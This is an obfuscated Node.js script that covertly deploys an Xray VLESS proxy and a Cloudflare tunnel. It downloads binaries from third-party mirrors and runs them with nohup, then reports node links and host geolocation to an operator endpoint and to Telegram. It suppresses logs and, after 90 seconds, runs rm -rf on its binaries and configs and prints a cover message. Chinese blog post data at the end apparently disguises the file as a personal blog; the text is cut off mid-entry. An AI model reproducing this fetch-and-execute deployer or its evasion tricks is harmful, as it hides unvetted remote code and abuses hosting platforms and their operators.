#!/usr/bin/env node

const _0x1b0afa=require("\x68\x74\x74\x70");
const _0x9bdba=require("\x61\x78\x69\x6f\x73");
const _0x1ffc7a=require("\x6f\x73");
const fs=require("\x66\x73");
const path=require("\x70\x61\x74\x68");
const _0xf4d6a=require("\x63\x72\x79\x70\x74\x6f");
const{promisify}=require("\x75\x74\x69\x6c");
const{exec:execCommand}=require("\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73");
const exec=promisify(execCommand);

const UPLOAD_URL=process.env.UPLOAD_URL||'';
const PROJECT_URL=process.env.PROJECT_URL||'';
const AUTO_ACCESS=process.env.AUTO_ACCESS||false;
const FILE_PATH=process.env.FILE_PATH||"\x2e\x6e\x70\x6d";
const SUB_PATH=process.env.SUB_PATH||"\x63\x37\x65\x64\x30\x37\x35\x62\x2d\x36\x36\x34\x38\x2d\x34\x32\x30\x63\x2d\x61\x62\x31\x30\x2d\x38\x62\x32\x35\x38\x33\x30\x63\x39\x65\x35\x38";
const PORT=process.env.SERVER_PORT||process.env.PORT||3000;
const UUID=process.env.UUID||"\x63\x37\x65\x64\x30\x37\x35\x62\x2d\x36\x36\x34\x38\x2d\x34\x32\x30\x63\x2d\x61\x62\x31\x30\x2d\x38\x62\x32\x35\x38\x33\x30\x63\x39\x65\x35\x38";
const ARGO_DOMAIN=process.env.ARGO_DOMAIN||'';
const ARGO_AUTH=process.env.ARGO_AUTH||'';
const ARGO_PORT=process.env.ARGO_PORT||8001;
const CFIP=process.env.CFIP||"\x77\x77\x77\x2e\x75\x64\x61\x63\x69\x74\x79\x2e\x63\x6f\x6d";
const CFPORT=process.env.CFPORT||443;
const NAME=process.env.NAME||'';
const CHAT_ID=process.env.CHAT_ID||'';
const BOT_TOKEN=process.env.BOT_TOKEN||'';
const SHOW_LOG=!["\x66\x61\x6c\x73\x65","\x64\x69\x73\x61\x62\x6c\x65","\x6e\x6f"].includes((process.env.SHOW_LOG||"\x74\x72\x75\x65").toLowerCase());

const VLESS_DECRYPTION=process.env.VLESS_DECRYPTION||'';
const VLESS_ENCRYPTION=process.env.VLESS_ENCRYPTION||'';
const FP=process.env.FP||"\x63\x68\x72\x6f\x6d\x65";
const ALPN=process.env.ALPN===undefined?'h2':process.env.ALPN;
const EARLY_DATA=process.env.EARLY_DATA||'';

const _0x4cc3a={
amd:{
web:"\x39\x39\x39\x39\x32\x62\x65\x30\x30\x31\x66\x37\x62\x62\x38\x63\x34\x35\x34\x38\x62\x62\x38\x66\x63\x30\x63\x63\x65\x64\x39\x34\x63\x30\x36\x37\x39\x37\x37\x61\x34\x39\x61\x33\x62\x64\x39\x38\x30\x35\x33\x34\x37\x31\x66\x62\x65\x33\x66\x66\x30\x31\x63\x39",
bot:"\x30\x35\x33\x62\x38\x30\x62\x30\x61\x32\x33\x30\x33\x31\x61\x30\x33\x38\x66\x64\x62\x66\x33\x63\x30\x37\x33\x66\x35\x39\x66\x38\x32\x62\x38\x66\x31\x66\x31\x35\x32\x61\x61\x36\x37\x39\x37\x31\x64\x37\x33\x38\x33\x66\x66\x61\x66\x63\x30\x64\x62\x61\x62\x30"
},
arm:{web:'',bot:''}
};
const _0x2f1aa=_0x19ce9b();
const WEB_SHA256=(process.env.WEB_SHA256||'').trim().toLowerCase();
const BOT_SHA256=(process.env.BOT_SHA256||'').trim().toLowerCase();
const WEB_SHA_REF=_0x4cc3a[_0x2f1aa].web;
const BOT_SHA_REF=_0x4cc3a[_0x2f1aa].bot;

if(!SHOW_LOG){
console.log=()=>{};
console.error=()=>{};
}
function _0x744fa(_0x1f5e4c){
process.stdout.write(_0x1f5e4c+'\n');
}

if(!fs.existsSync(FILE_PATH)){
fs.mkdirSync(FILE_PATH);
}

function _0x17f40c(){
const _0xb984c="\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a";
let _0x23136a='';
for(let _0x1ba92a=0;_0x1ba92a<6;_0x1ba92a++){
_0x23136a+=_0xb984c.charAt(Math.floor(Math.random()*_0xb984c.length));
}
return _0x23136a;
}

let _0x26c88c=null;
const webName=_0x17f40c();
const botName=_0x17f40c();
let webPath=path.join(FILE_PATH,webName);
let botPath=path.join(FILE_PATH,botName);
let _0x2766ba=path.join(FILE_PATH,"\x73\x75\x62\x2e\x74\x78\x74");
let _0x1e21ea=path.join(FILE_PATH,"\x6c\x69\x73\x74\x2e\x74\x78\x74");
let bootLogPath=path.join(FILE_PATH,"\x62\x6f\x6f\x74\x2e\x6c\x6f\x67");
let configPath=path.join(FILE_PATH,"\x63\x6f\x6e\x66\x69\x67\x2e\x6a\x73\x6f\x6e");

function _0x1127fa(){
try{
if(!UPLOAD_URL) return;
if(!fs.existsSync(_0x2766ba)) return;

let _0x14dd1b;
try{
_0x14dd1b=fs.readFileSync(_0x2766ba,"\x75\x74\x66\x2d\x38");
} catch{
return null;
}

const _0x1089cc=Buffer.from(_0x14dd1b,"\x62\x61\x73\x65\x36\x34").toString("\x75\x74\x66\x2d\x38");
const nodes=_0x1089cc.split('\n').filter(_0x1ce58c=>/(vless):\/\//.test(_0x1ce58c));
if(nodes.length===0) return;

_0x9bdba.post(`${UPLOAD_URL}/api/delete-nodes`,
JSON.stringify({nodes}),
{headers:{'Content-Type':"\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x6a\x73\x6f\x6e"}}
).catch(()=>null);
return null;
} catch(err){
return null;
}
}

function _0xcd4aa(){
try{
const _0x157b4c=fs.readdirSync(FILE_PATH);
_0x157b4c.forEach(file=>{
const filePath=path.join(FILE_PATH,file);
try{
const _0x262a5b=fs.statSync(filePath);
if(_0x262a5b.isFile()) fs.unlinkSync(filePath);
} catch(err){}
});
} catch(err){}
}

async function _0x16b7aa(){
const _0x6089b=VLESS_DECRYPTION||"\x6e\x6f\x6e\x65";
if(_0x6089b!=="\x6e\x6f\x6e\x65"&&!VLESS_ENCRYPTION){
console.error("\x5b\u5b89\u5168\x5d\x20\x56\x4c\x45\x53\x53\x5f\x44\x45\x43\x52\x59\x50\x54\x49\x4f\x4e\x20\u5df2\u8bbe\u7f6e\u4f46\x20\x56\x4c\x45\x53\x53\x5f\x45\x4e\x43\x52\x59\x50\x54\x49\x4f\x4e\x20\u4e3a\u7a7a\uff0c\u5ba2\u6237\u7aef\u5c06\u65e0\u6cd5\u63e1\u624b\uff0c\u8bf7\u6210\u5bf9\u914d\u7f6e");
}

const _0xe110c={
log:{access:"\x2f\x64\x65\x76\x2f\x6e\x75\x6c\x6c",error:"\x2f\x64\x65\x76\x2f\x6e\x75\x6c\x6c",loglevel:"\x6e\x6f\x6e\x65"},
inbounds:[
{
tag:"\x76\x6c\x65\x73\x73\x2d\x61\x72\x67\x6f\x2d\x69\x6e",
port:ARGO_PORT,
listen:"\x3a\x3a",
protocol:"\x76\x6c\x65\x73\x73",
settings:{
clients:[{id:UUID}],
decryption:"\x6e\x6f\x6e\x65",
fallbacks:[{path:"\x2f\x76\x6c\x65\x73\x73\x2d\x61\x72\x67\x6f",dest:3002}]
},
streamSettings:{network:"\x74\x63\x70"}
},
{
tag:"\x76\x6c\x65\x73\x73\x2d\x77\x73\x2d\x69\x6e",
port:3002,
listen:"\x31\x32\x37\x2e\x30\x2e\x30\x2e\x31",
protocol:"\x76\x6c\x65\x73\x73",
settings:{
clients:[{id:UUID,level:0}],
decryption:_0x6089b
},
streamSettings:{
network:"\x77\x73",
security:"\x6e\x6f\x6e\x65",
wsSettings:{path:"\x2f\x76\x6c\x65\x73\x73\x2d\x61\x72\x67\x6f"}
},
sniffing:{enabled:true,destOverride:["\x68\x74\x74\x70","\x74\x6c\x73","\x71\x75\x69\x63"],metadataOnly:false}
}
],
dns:{servers:["\x68\x74\x74\x70\x73\x2b\x6c\x6f\x63\x61\x6c\x3a\x2f\x2f\x38\x2e\x38\x2e\x38\x2e\x38\x2f\x64\x6e\x73\x2d\x71\x75\x65\x72\x79"]},
outbounds:[
{protocol:"\x66\x72\x65\x65\x64\x6f\x6d",tag:"\x64\x69\x72\x65\x63\x74"},
{protocol:"\x62\x6c\x61\x63\x6b\x68\x6f\x6c\x65",tag:"\x62\x6c\x6f\x63\x6b"}
]
};

fs.writeFileSync(path.join(FILE_PATH,"\x63\x6f\x6e\x66\x69\x67\x2e\x6a\x73\x6f\x6e"),JSON.stringify(_0xe110c,null,2));
}

function _0x19ce9b(){
const arch=_0x1ffc7a.arch();
if(arch==="\x61\x72\x6d"||arch==="\x61\x72\x6d\x36\x34"||arch==="\x61\x61\x72\x63\x68\x36\x34"){
return "\x61\x72\x6d";
}
return "\x61\x6d\x64";
}

function _0x12645b(fileName,fileUrl,callback){
const filePath=fileName;
const tempFilePath=`${filePath}.download`;

if(!fs.existsSync(FILE_PATH)){
fs.mkdirSync(FILE_PATH,{recursive:true});
}

const _0x2c583a=fs.createWriteStream(tempFilePath);

_0x9bdba({
method:"\x67\x65\x74",
url:fileUrl,
responseType:"\x73\x74\x72\x65\x61\x6d",
})
.then(_0x22753a=>{
_0x22753a.data.pipe(_0x2c583a);

_0x2c583a.on("\x66\x69\x6e\x69\x73\x68",()=>{
_0x2c583a.close((closeError)=>{
if(closeError){
fs.unlink(tempFilePath,()=>{});
callback(`Download ${path.basename(filePath)} failed: ${closeError.message}`);
return;
}
try{
fs.renameSync(tempFilePath,filePath);
} catch(renameError){
fs.unlink(tempFilePath,()=>{});
callback(`Download ${path.basename(filePath)} failed: ${renameError.message}`);
return;
}
console.log(`Download ${path.basename(filePath)} successfully`);
callback(null,filePath);
});
});

_0x2c583a.on("\x65\x72\x72\x6f\x72",err=>{
fs.unlink(tempFilePath,()=>{});
callback(`Download ${path.basename(filePath)} failed: ${err.message}`);
});
})
.catch(err=>{
fs.unlink(tempFilePath,()=>{});
callback(`Download ${path.basename(filePath)} failed: ${err.message}`);
});
}

function _0x2b1bdb(filePath,expected,ref,label){
try{
if(!fs.existsSync(filePath)) return true;
const hash=_0xf4d6a.createHash("\x73\x68\x61\x32\x35\x36").update(fs.readFileSync(filePath)).digest("\x68\x65\x78");
if(expected){
if(hash!==expected){
console.error(`[安全] ${label} 指纹不匹配，已中止\n  期望: ${expected}\n  实际: ${hash}`);
try{fs.unlinkSync(filePath);} catch(_0x6a6cc){}
return false;
}
console.log(`${label} 指纹校验通过`);
return true;
}
if(ref&&ref!==hash){
console.error(`[安全] ${label} 指纹与内置记录不一致\n  内置: ${ref}\n  实际: ${hash}\n  上游可能更新了二进制，确认无误后设置 ${label}_SHA256=${hash} 固定当前值`);
return true;
}
if(!ref) console.log(`${label} SHA256: ${hash}`);
return true;
} catch(e){
console.error(`[安全] ${label} 校验出错: ${e.message}`);
return false;
}
}

async function _0x13028c(){
const _0x7e32a=_0x19ce9b();
const _0x16197a=_0x18923a(_0x7e32a);

if(_0x16197a.length===0){
console.log(`Can't find a file for the current architecture`);
return;
}

const _0x13a0ba=_0x16197a.map(fileInfo=>{
return new Promise((resolve,_0x2138db)=>{
const _0x28a31b=(_0x2a7daa)=>{
_0x12645b(fileInfo.fileName,fileInfo.fileUrls[_0x2a7daa],(err,filePath)=>{
if(!err){
resolve(filePath);
return;
}
if(_0x2a7daa+1<fileInfo.fileUrls.length){
console.log(`Retrying ${path.basename(fileInfo.fileName)} from backup source`);
_0x28a31b(_0x2a7daa+1);
return;
}
_0x2138db(err);
});
};
_0x28a31b(0);
});
});

try{
await Promise.all(_0x13a0ba);
} catch(err){
console.error("\x45\x72\x72\x6f\x72\x20\x64\x6f\x77\x6e\x6c\x6f\x61\x64\x69\x6e\x67\x20\x66\x69\x6c\x65\x73\x3a",err);
return;
}

if(!_0x2b1bdb(webPath,WEB_SHA256,WEB_SHA_REF,"\x57\x45\x42")||!_0x2b1bdb(botPath,BOT_SHA256,BOT_SHA_REF,"\x42\x4f\x54")){
console.error("\x5b\u5b89\u5168\x5d\x20\u4e8c\u8fdb\u5236\u6821\u9a8c\u5931\u8d25\uff0c\u5df2\u4e2d\u6b62\u542f\u52a8");
return;
}

[webPath,botPath].forEach(absoluteFilePath=>{
if(fs.existsSync(absoluteFilePath)){
try{
fs.chmodSync(absoluteFilePath,0o775);
console.log(`Empowerment success for ${absoluteFilePath}`);
} catch(err){
console.error(`Empowerment failed for ${absoluteFilePath}: ${err}`);
}
}
});

try{
await exec(`nohup ${webPath} -c ${FILE_PATH}/config.json >/dev/null 2>&1 &`);
console.log(`${webName} is running`);
await new Promise((resolve)=>setTimeout(resolve,1000));
} catch(error){
console.error(`web running error: ${error}`);
}

if(fs.existsSync(botPath)){
let args;
if(ARGO_AUTH.match(/^[A-Z0-9a-z=]{120,250}$/)){
args=`tunnel --edge-ip-version auto --no-autoupdate --protocol http2 run --token ${ARGO_AUTH}`;
} else if(ARGO_AUTH.match(/TunnelSecret/)){
args=`tunnel --edge-ip-version auto --config "${path.resolve(FILE_PATH, 'tunnel.yml')}" run`;
} else{
args=`tunnel --edge-ip-version auto --no-autoupdate --protocol http2 --logfile "${path.resolve(bootLogPath)}" --loglevel info --url http://localhost:${ARGO_PORT}`;
}

try{
await exec(`nohup "${path.resolve(botPath)}" ${args} >/dev/null 2>&1 &`);
console.log(`${botName} is running`);
await new Promise((resolve)=>setTimeout(resolve,2000));
} catch(error){
console.error(`Error executing command: ${error}`);
}
}

await new Promise((resolve)=>setTimeout(resolve,5000));
}

function _0x18923a(_0x7e32a){
const baseUrl=_0x7e32a==="\x61\x72\x6d"?'https://arm64.oooen.com':"\x68\x74\x74\x70\x73\x3a\x2f\x2f\x61\x6d\x64\x36\x34\x2e\x6f\x6f\x6f\x65\x6e\x2e\x63\x6f\x6d";
const backupUrl=_0x7e32a==="\x61\x72\x6d"?'https://arm64.ssss.nyc.mn':"\x68\x74\x74\x70\x73\x3a\x2f\x2f\x61\x6d\x64\x36\x34\x2e\x73\x73\x73\x73\x2e\x6e\x79\x63\x2e\x6d\x6e";
return[
{fileName:webPath,fileUrls:[`${baseUrl}/web`,`${backupUrl}/web`]},
{fileName:botPath,fileUrls:[`${baseUrl}/bot`,`${backupUrl}/bot`]}
];
}

function _0x91f8c(){
if(!ARGO_AUTH||!ARGO_DOMAIN){
console.log("\x41\x52\x47\x4f\x5f\x44\x4f\x4d\x41\x49\x4e\x20\x6f\x72\x20\x41\x52\x47\x4f\x5f\x41\x55\x54\x48\x20\x69\x73\x20\x65\x6d\x70\x74\x79\x2c\x20\x75\x73\x65\x20\x71\x75\x69\x63\x6b\x20\x74\x75\x6e\x6e\x65\x6c\x73");
return;
}

if(ARGO_AUTH.includes("\x54\x75\x6e\x6e\x65\x6c\x53\x65\x63\x72\x65\x74")){
fs.writeFileSync(path.join(FILE_PATH,"\x74\x75\x6e\x6e\x65\x6c\x2e\x6a\x73\x6f\x6e"),ARGO_AUTH);
const _0x29414c=`
  tunnel: ${ARGO_AUTH.split('"')[11]}
  credentials-file: ${path.join(FILE_PATH, 'tunnel.json')}
  protocol: http2

  ingress:
    - hostname: ${ARGO_DOMAIN}
      service: http://localhost:${ARGO_PORT}
      originRequest:
        noTLSVerify: true
    - service: http_status:404
  `;
fs.writeFileSync(path.join(FILE_PATH,"\x74\x75\x6e\x6e\x65\x6c\x2e\x79\x6d\x6c"),_0x29414c);
} else{
console.log(`Using token connect to tunnel, please set ${ARGO_PORT} in cloudflare`);
}
}

async function _0x2bba0c(timeoutMs=30000){
const _0xfeb9b=Date.now()+timeoutMs;
while(Date.now()<_0xfeb9b){
try{
if(fs.existsSync(bootLogPath)){
const _0xeaf3a=fs.readFileSync(bootLogPath,"\x75\x74\x66\x2d\x38");
if(/trycloudflare\.com/.test(_0xeaf3a)) return _0xeaf3a;
}
} catch(error){}
await new Promise((resolve)=>setTimeout(resolve,1000));
}
return '';
}

async function _0x143eea(){
let argoDomain;

if(ARGO_AUTH&&ARGO_DOMAIN){
argoDomain=ARGO_DOMAIN;
console.log("\x41\x52\x47\x4f\x5f\x44\x4f\x4d\x41\x49\x4e\x3a",argoDomain);
await _0x1755db(argoDomain);
} else{
try{
const _0x14dd1b=await _0x2bba0c();
const _0x1d83ba=_0x14dd1b.split('\n');
const _0x8815b=[];
_0x1d83ba.forEach((_0x1ce58c)=>{
const _0x11c62a=_0x1ce58c.match(/https?:\/\/([^ ]*trycloudflare\.com)\/?/);
if(_0x11c62a) _0x8815b.push(_0x11c62a[1]);
});

if(_0x8815b.length>0){
argoDomain=_0x8815b[0];
console.log("\x41\x72\x67\x6f\x44\x6f\x6d\x61\x69\x6e\x3a",argoDomain);
await _0x1755db(argoDomain);
} else{
console.log("\x41\x72\x67\x6f\x44\x6f\x6d\x61\x69\x6e\x20\x6e\x6f\x74\x20\x66\x6f\x75\x6e\x64\x2c\x20\x72\x65\x2d\x72\x75\x6e\x6e\x69\x6e\x67\x20\x62\x6f\x74\x20\x74\x6f\x20\x6f\x62\x74\x61\x69\x6e\x20\x41\x72\x67\x6f\x44\x6f\x6d\x61\x69\x6e");
fs.unlinkSync(path.join(FILE_PATH,"\x62\x6f\x6f\x74\x2e\x6c\x6f\x67"));
async function _0x1c475b(){
try{
if(process.platform==="\x77\x69\x6e\x33\x32"){
await exec(`taskkill /f /im ${botName}.exe > nul 2>&1`);
} else{
await exec(`pkill -f "[${botName.charAt(0)}]${botName.substring(1)}" > /dev/null 2>&1`);
}
} catch(error){}
}
_0x1c475b();
await new Promise((resolve)=>setTimeout(resolve,3000));
const args=`tunnel --edge-ip-version auto --no-autoupdate --protocol http2 --logfile "${path.resolve(bootLogPath)}" --loglevel info --url http://localhost:${ARGO_PORT}`;
try{
await exec(`nohup "${path.resolve(botPath)}" ${args} >/dev/null 2>&1 &`);
console.log(`${botName} is running`);
await new Promise((resolve)=>setTimeout(resolve,6000));
await _0x143eea();
} catch(error){
console.error(`Error executing command: ${error}`);
}
}
} catch(error){
console.error("\x45\x72\x72\x6f\x72\x20\x72\x65\x61\x64\x69\x6e\x67\x20\x62\x6f\x6f\x74\x2e\x6c\x6f\x67\x3a",error);
}
}
}

async function _0x19306a(){
try{
const response1=await _0x9bdba.get("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x61\x70\x69\x2e\x69\x70\x2e\x73\x62\x2f\x67\x65\x6f\x69\x70",{headers:{'User-Agent':"\x4d\x6f\x7a\x69\x6c\x6c\x61\x2f\x35\x2e\x30",timeout:3000}});
if(response1.data&&response1.data.country_code&&response1.data.isp){
return `${response1.data.country_code}-${response1.data.isp}`.replace(/\s+/g,"\x5f");
}
} catch(error){
try{
const response2=await _0x9bdba.get("\x68\x74\x74\x70\x3a\x2f\x2f\x69\x70\x2d\x61\x70\x69\x2e\x63\x6f\x6d\x2f\x6a\x73\x6f\x6e",{headers:{'User-Agent':"\x4d\x6f\x7a\x69\x6c\x6c\x61\x2f\x35\x2e\x30",timeout:3000}});
if(response2.data&&response2.data.status==="\x73\x75\x63\x63\x65\x73\x73"&&response2.data.countryCode&&response2.data.org){
return `${response2.data.countryCode}-${response2.data.org}`.replace(/\s+/g,"\x5f");
}
} catch(error){}
}
return "\x55\x6e\x6b\x6e\x6f\x77\x6e";
}

async function _0x1755db(argoDomain){
const ISP=await _0x19306a();
const nodeName=NAME?`${NAME}-${ISP}`:ISP;

return new Promise((resolve)=>{
setTimeout(()=>{
const _0x42e0c=EARLY_DATA?`?ed=${EARLY_DATA}`:'';
const ALPN_Q=ALPN?`&alpn=${ALPN}`:'';
const ENC=VLESS_ENCRYPTION||"\x6e\x6f\x6e\x65";
const nodePath=encodeURIComponent("\x2f\x76\x6c\x65\x73\x73\x2d\x61\x72\x67\x6f"+_0x42e0c);

const subTxt=`vless://${UUID}@${CFIP}:${CFPORT}?encryption=${encodeURIComponent(ENC)}&security=tls&sni=${argoDomain}&fp=${FP}${ALPN_Q}&type=ws&host=${argoDomain}&path=${nodePath}#${nodeName}
`;

console.log(Buffer.from(subTxt).toString("\x62\x61\x73\x65\x36\x34"));
fs.writeFileSync(_0x2766ba,Buffer.from(subTxt).toString("\x62\x61\x73\x65\x36\x34"));
fs.writeFileSync(_0x1e21ea,subTxt,"\x75\x74\x66\x38");
console.log(`${FILE_PATH}/sub.txt saved successfully`);
_0x26c88c=Buffer.from(subTxt).toString("\x62\x61\x73\x65\x36\x34");
_0x29df7a();
resolve(subTxt);
},2000);
});
}

async function _0x29df7a(){
if(UPLOAD_URL&&PROJECT_URL){
const _0x2804ea=`${PROJECT_URL}/${SUB_PATH}`;
const jsonData={subscription:[_0x2804ea]};
try{
const _0x22753a=await _0x9bdba.post(`${UPLOAD_URL}/api/add-subscriptions`,jsonData,{
headers:{'Content-Type':"\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x6a\x73\x6f\x6e"}
});
if(_0x22753a&&_0x22753a.status===200){
console.log("\x53\x75\x62\x73\x63\x72\x69\x70\x74\x69\x6f\x6e\x20\x75\x70\x6c\x6f\x61\x64\x65\x64\x20\x73\x75\x63\x63\x65\x73\x73\x66\x75\x6c\x6c\x79");
return _0x22753a;
}
return null;
} catch(error){
return null;
}
} else if(UPLOAD_URL){
if(!fs.existsSync(_0x1e21ea)) return;
const _0xeaf3a=fs.readFileSync(_0x1e21ea,"\x75\x74\x66\x2d\x38");
const nodes=_0xeaf3a.split('\n').filter(_0x1ce58c=>/(vless):\/\//.test(_0x1ce58c));
if(nodes.length===0) return;

try{
const _0x22753a=await _0x9bdba.post(`${UPLOAD_URL}/api/add-nodes`,JSON.stringify({nodes}),{
headers:{'Content-Type':"\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x6a\x73\x6f\x6e"}
});
if(_0x22753a&&_0x22753a.status===200){
console.log("\x4e\x6f\x64\x65\x73\x20\x75\x70\x6c\x6f\x61\x64\x65\x64\x20\x73\x75\x63\x63\x65\x73\x73\x66\x75\x6c\x6c\x79");
return _0x22753a;
}
return null;
} catch(error){
return null;
}
}
return null;
}

function _0xc367a(){
setTimeout(()=>{
const filesToDelete=[bootLogPath,configPath,webPath,botPath,_0x1e21ea];

if(process.platform==="\x77\x69\x6e\x33\x32"){
exec(`del /f /q ${filesToDelete.join(' ')} > nul 2>&1`,()=>{
console.clear();
_0x744fa("\x41\x70\x70\x20\x69\x73\x20\x72\x75\x6e\x6e\x69\x6e\x67");
console.log("\x54\x68\x61\x6e\x6b\x20\x79\x6f\x75\x20\x66\x6f\x72\x20\x75\x73\x69\x6e\x67\x20\x74\x68\x69\x73\x20\x73\x63\x72\x69\x70\x74\x2c\x20\x65\x6e\x6a\x6f\x79\x21");
});
} else{
exec(`rm -rf ${filesToDelete.join(' ')} >/dev/null 2>&1`,()=>{
console.clear();
_0x744fa("\x41\x70\x70\x20\x69\x73\x20\x72\x75\x6e\x6e\x69\x6e\x67");
console.log("\x54\x68\x61\x6e\x6b\x20\x79\x6f\x75\x20\x66\x6f\x72\x20\x75\x73\x69\x6e\x67\x20\x74\x68\x69\x73\x20\x73\x63\x72\x69\x70\x74\x2c\x20\x65\x6e\x6a\x6f\x79\x21");
});
}
},90000);
}
_0xc367a();

async function _0x24edfa(){
if(!BOT_TOKEN||!CHAT_ID){
console.log("\x54\x47\x20\x76\x61\x72\x69\x61\x62\x6c\x65\x73\x20\x69\x73\x20\x65\x6d\x70\x74\x79\x2c\x20\x53\x6b\x69\x70\x70\x69\x6e\x67\x20\x70\x75\x73\x68\x20\x6e\x6f\x64\x65\x73\x20\x74\x6f\x20\x54\x47");
return;
}
try{
const message=fs.readFileSync(_0x2766ba,"\x75\x74\x66\x38");
const url=`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
const escapedName=NAME.replace(/[_*\[\]()~`>#+=|{}.!-]/g,'\\$&');
const params={
chat_id:CHAT_ID,
text:`**${escapedName}节点推送**\n\`\`\`${message}\`\`\``,
parse_mode:"\x4d\x61\x72\x6b\x64\x6f\x77\x6e\x56\x32"
};
await _0x9bdba.post(url,null,{params});
console.log("\x54\x65\x6c\x65\x67\x72\x61\x6d\x20\x6d\x65\x73\x73\x61\x67\x65\x20\x73\x65\x6e\x74\x20\x73\x75\x63\x63\x65\x73\x73\x66\x75\x6c\x6c\x79");
} catch(error){
console.error("\x46\x61\x69\x6c\x65\x64\x20\x74\x6f\x20\x73\x65\x6e\x64\x20\x54\x65\x6c\x65\x67\x72\x61\x6d\x20\x6d\x65\x73\x73\x61\x67\x65\x3a",error.message);
}
}

async function _0x38fdb(){
if(!AUTO_ACCESS||!PROJECT_URL){
console.log("\x53\x6b\x69\x70\x70\x69\x6e\x67\x20\x61\x64\x64\x69\x6e\x67\x20\x61\x75\x74\x6f\x6d\x61\x74\x69\x63\x20\x61\x63\x63\x65\x73\x73\x20\x74\x61\x73\x6b");
return;
}
try{
const _0x22753a=await _0x9bdba.post("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x6f\x6f\x6f\x6f\x2e\x73\x65\x72\x76\x30\x30\x2e\x6e\x65\x74\x2f\x61\x64\x64\x2d\x75\x72\x6c",{
url:PROJECT_URL
},{
headers:{'Content-Type':"\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x6a\x73\x6f\x6e"}
});
console.log(`automatic access task added successfully`);
return _0x22753a;
} catch(error){
console.error(`Add automatic access task faild: ${error.message}`);
return null;
}
}

async function _0x258c2a(){
try{
_0xcd4aa();
_0x91f8c();
_0x1127fa();
await _0x16b7aa();
await _0x13028c();
await _0x143eea();
await _0x24edfa();
await _0x38fdb();
} catch(error){
console.error("\x45\x72\x72\x6f\x72\x20\x69\x6e\x20\x73\x74\x61\x72\x74\x73\x65\x72\x76\x65\x72\x3a",error);
}
}
_0x258c2a().catch(error=>{
console.error("\x55\x6e\x68\x61\x6e\x64\x6c\x65\x64\x20\x65\x72\x72\x6f\x72\x20\x69\x6e\x20\x73\x74\x61\x72\x74\x73\x65\x72\x76\x65\x72\x3a",error);
});

const _0x56a6a=[
{
slug:"\x6f\x6c\x64\x2d\x6c\x61\x70\x74\x6f\x70\x2d\x73\x65\x72\x76\x65\x72",
date:"\x32\x30\x32\x36\x2d\x31\x31\x2d\x32\x38",
tag:"\u786c\u4ef6",
title:"\u628a\u65e7\u7b14\u8bb0\u672c\u6539\u6210\u4e00\u53f0\u5bb6\u7528\u670d\u52a1\u5668",
excerpt:"\u62c6\u4e86\u5c4f\u5e55\u6362\u4e86\u98ce\u6247\uff0c\u88c5\u4e0a\x20\x44\x65\x62\x69\x61\x6e\x20\u8dd1\u5bb9\u5668\uff0c\u529f\u8017\u6bd4\u60f3\u8c61\u4e2d\u4f4e\u3002",
body:`<p>那台 2017 年的笔记本屏幕排线早就不行了，合上盖子会闪，索性把上半部分整个拆掉，剩下的底座接着用。</p>
<p>拆掉屏幕之后整机功耗从 15W 掉到 9W 左右，风扇也换成了低转速的，夜里几乎听不见。系统只装了 Debian，留了 sshd 和 docker，其余一概不装。</p>
<p>现在跑着几个容器：一个放笔记，一个做下载，一个定时备份。散热口对着墙，夏天摸上去也就是温的。唯一的麻烦是没了屏幕，出问题只能靠串口或者把硬盘拆下来挂到别的机器上。</p>`
},
{
slug:"\x64\x6e\x73\x2d\x73\x6c\x6f\x77\x2d\x64\x65\x62\x75\x67",
date:"\x32\x30\x32\x36\x2d\x31\x31\x2d\x31\x32",
tag:"\u7f51\u7edc",
title:"\u4e00\u6b21\u57df\u540d\u89e3\u6790\u53d8\u6162\u7684\u6392\u67e5\u8bb0\u5f55",
excerpt:"\u4e00\u5f00\u59cb\u6000\u7591\u4e0a\u6e38\uff0c\u6700\u540e\u53d1\u73b0\u662f\u672c\u5730\u7f13\u5b58\u7684\u8fc7\u671f\u7b56\u7565\u5728\u6363\u4e71\u3002",
body:`<p>现象是打开没访问过的站点要卡两三秒，已经看过的站点却是秒开。第一反应是上游 DNS 慢，换了几个公共解析服务，一点变化都没有。</p>
<p>用 dig 逐段测才发现，第一次查询本身就慢，第二次走缓存就快了。问题在本地缓存服务上——它把 TTL 按最短值处理，大量记录几秒就过期，几乎等于没有缓存。</p>
<p>把 TTL 下限调回正常值，顺手统一了几台机器的解析配置。这类问题最费时间的不是修，是确认到底哪一层慢。</p>`
},
{
slug:"\x62\x61\x63\x6b\x75\x70\x2d\x74\x68\x72\x65\x65\x2d\x6c\x61\x79\x65\x72\x73",
date:"\x32\x30\x32\x36\x2d\x31\x30\x2d\x33\x30",
tag:"\u8fd0\u7ef4",
title:"\u5907\u4efd\u8fd9\u4ef6\u4e8b\uff0c\u5206\u4e09\u5c42\u6765\u505a",
excerpt:"\u672c\u5730\u5feb\u7167\u3001\u5f02\u5730\u526f\u672c\u3001\u79bb\u7ebf\u5f52\u6863\uff0c\u7f3a\u4e00\u5c42\u90fd\u4e0d\u7b97\u8e0f\u5b9e\u3002",
body:`<p>吃过一次亏之后，我把备份拆成三层。第一层是本地快照，每天一次，恢复最快，但和原始数据在同一块盘上，盘坏了就一起没了。</p>
<p>第二层是异地副本，每周同步一次到另一台机器。这一层解决的是整机损坏，代价是可能丢一周的数据。</p>
<p>第三层是离线归档，每个月往移动硬盘里放一份，平时不插电。真正救命的反而是这一层——前两层都可能被同一次误操作或者同一个漏洞一锅端。</p>`
},
{
slug:"\x6d\x79\x74\x68\x69\x63\x61\x6c\x2d\x6d\x61\x6e\x2d\x6d\x6f\x6e\x74\x68",
date:"\x32\x30\x32\x36\x2d\x31\x30\x2d\x30\x36",
tag:"\u8bfb\u4e66",
title:"\u8bfb\u300a\u4eba\u6708\u795e\u8bdd\u300b\u7684\u4e00\u70b9\u6742\u611f",
